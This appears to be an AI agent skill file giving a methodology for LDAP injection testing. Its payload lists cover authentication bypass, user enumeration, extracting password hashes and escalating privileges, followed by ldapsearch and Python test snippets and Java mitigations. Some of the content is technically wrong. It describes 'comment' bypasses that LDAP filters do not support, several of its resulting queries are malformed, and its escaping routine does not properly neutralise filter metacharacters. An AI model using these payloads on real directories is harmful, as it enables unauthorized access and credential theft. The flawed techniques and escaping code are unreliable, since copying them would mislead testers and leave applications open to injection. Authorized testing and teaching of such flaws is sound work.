---
name: ldap-injection-testing
description: Professional skills and methodology for testing LDAP injection vulnerabilities
version: 1.0.0
---

# LDAP Injection Vulnerability Testing

## Overview

LDAP injection is a vulnerability similar to SQL injection that exploits flaws in the construction of LDAP query statements, potentially leading to information disclosure, privilege escalation, and other security issues. This skill set provides methods for detecting, exploiting, and mitigating LDAP injection vulnerabilities.

## Vulnerability Principle

Applications directly concatenate user input into LDAP query statements without sufficient validation or filtering, allowing attackers to modify query logic.

**Dangerous Code Example:**
```java
String filter = "(&(cn=" + userInput + ")(userPassword=" + password + "))";
ldapContext.search(baseDN, filter, ...);
```

## LDAP Fundamentals

### Query Syntax

**Basic Queries:**
```
(cn=John)
(objectClass=person)
(&(cn=John)(mail=john@example.com))
(|(cn=John)(cn=Jane))
(!(cn=John))
```

### Special Characters

**Characters Requiring Escaping:**
- `(` `)` - Parentheses
- `*` - Wildcard
- `\` - Escape character
- `/` - Path separator
- `NUL` - Null character

## Testing Methods

### 1. Identify LDAP Input Points

**Common Functions:**
- User login
- User search
- Directory browsing
- Permission verification

### 2. Basic Detection

**Test Special Characters:**
```
*)(&
*)(|
*))(
*))%00
```

**Test Logical Operators:**
```
*)(&(cn=*
*)(|(cn=*
*))(!(cn=*
```

### 3. Authentication Bypass

**Basic Bypass:**
```
Username: *)(&
Password: *
Query: (&(cn=*)(&)(userPassword=*))
```

**More Precise Bypass:**
```
Username: admin)(&(cn=admin
Password: *))
Query: (&(cn=admin)(&(cn=admin)(userPassword=*)))
```

### 4. Information Disclosure

**Enumerate Users:**
```
*)(cn=*
*)(uid=*
*)(mail=*
```

**Retrieve Attributes:**
```
*)(|(cn=*)(userPassword=*
*)(|(objectClass=*)(cn=*
```

## Exploitation Techniques

### Authentication Bypass

**Method 1: Logic Bypass**
```
Input: *)(&
Query: (&(cn=*)(&)(userPassword=*))
Result: Matches all users
```

**Method 2: Comment Bypass**
```
Input: admin)(&(cn=admin
Query: (&(cn=admin)(&(cn=admin)(userPassword=*)))
```

**Method 3: Wildcard**
```
Input: *)(|(cn=*)(userPassword=*
Query: (&(cn=*)(|(cn=*)(userPassword=*)(userPassword=*))
```

### Information Disclosure

**Enumerate All Users:**
```
Search: *)(cn=*
Result: Returns all cn attributes
```

**Retrieve Password Hashes:**
```
Search: *)(|(cn=*)(userPassword=*
Result: Returns user and password hashes
```

**Retrieve Sensitive Attributes:**
```
Search: *)(|(cn=*)(mail=*)(telephoneNumber=*
Result: Returns multiple sensitive attributes
```

### Privilege Escalation

**Modify Query Logic:**
```
Original: (&(cn=user)(memberOf=CN=Users,DC=example,DC=com))
Injection: user)(memberOf=CN=Admins,DC=example,DC=com))(|(cn=user
Result: May bypass permission checks
```

## Bypass Techniques

### Encoding Bypass

**URL Encoding:**
```
*)(& → %2A%29%28%26
*)(| → %2A%29%28%7C
```

**Unicode Encoding:**
```
* → \u002A
( → \u0028
) → \u0029
```

### Comment Bypass

**Using Comments:**
```
*)(&(cn=*
*)(|(cn=*
```

### Null Byte Injection

**Using NULL Bytes:**
```
*))%00
```

## Tool Usage

### JXplorer

**Graphical LDAP Client:**
- Connect to LDAP server
- Browse directory structure
- Execute query tests

### ldapsearch

```bash
# Basic Query
ldapsearch -x -H ldap://target.com -b "dc=example,dc=com" "(cn=*)"

# Test Injection
ldapsearch -x -H ldap://target.com -b "dc=example,dc=com" "(cn=*)(&"
```

### Burp Suite

1. Intercept LDAP query requests
2. Modify query parameters
3. Observe response results

### Python Script

```python
import ldap3

server = ldap3.Server('ldap://target.com')
conn = ldap3.Connection(server, authentication=ldap3.SIMPLE,
                        user='cn=admin,dc=example,dc=com',
                        password='password')

# Test Injection
filter_str = '*)(&'
conn.search('dc=example,dc=com', filter_str)
print(conn.entries)
```

## Verification and Reporting

### Verification Steps

1. Confirm control over LDAP queries
2. Verify authentication bypass or information disclosure
3. Assess impact (unauthorized access, data leakage, etc.)
4. Record complete POCs

### Reporting Key Points

- Vulnerability location and input parameters
- LDAP query construction method
- Complete exploitation steps and PoCs
- Remediation suggestions (input validation, parameterized queries, etc.)

## Mitigation Measures

### Recommended Solutions

1. **Input Validation**
   ```java
   private static final String[] LDAP_ESCAPE_CHARS = 
       {"\\", "*", "(", ")", "\0", "/"};
   
   public static String escapeLDAP(String input) {
       if (input == null) {
         return null;
       }
       StringBuilder sb = new StringBuilder();
       for (int i = 0; i < input.length(); i++) {
         char c = input.charAt(i);
         if (Arrays.asList(LDAP_ESCAPE_CHARS).contains(String.valueOf(c))) {
           sb.append("\\");
         }
         sb.append(c);
       }
       return sb.toString();
   }
   ```

2. **Parameterized Queries**
   ```java
   // Use parameterization features of the LDAP API
   String filter = "(&(cn={0})(userPassword={1}))";
   Object[] args = {escapedCN, escapedPassword};
   // Construct query using the API
   ```

3. **Whitelist Validation**
   ```java
   // Allow only specific characters
   if (!input.matches("^[a-zA-Z0-9@._-]+$")) {
       throw new IllegalArgumentException("Invalid input");
   }
   ```

4. **Least Privilege**
   - LDAP connections use minimum privilege accounts
   - Restrict queryable attributes
   - Use access control lists

5. **Error Handling**
   - Do not return detailed error messages
   - Provide uniform error responses
   - Log errors appropriately

## Precautions

- Conduct testing only in authorized environments
- Note syntax differences between LDAP servers
- Avoid impacting the directory during testing
- Understand the configuration of the target LDAP server
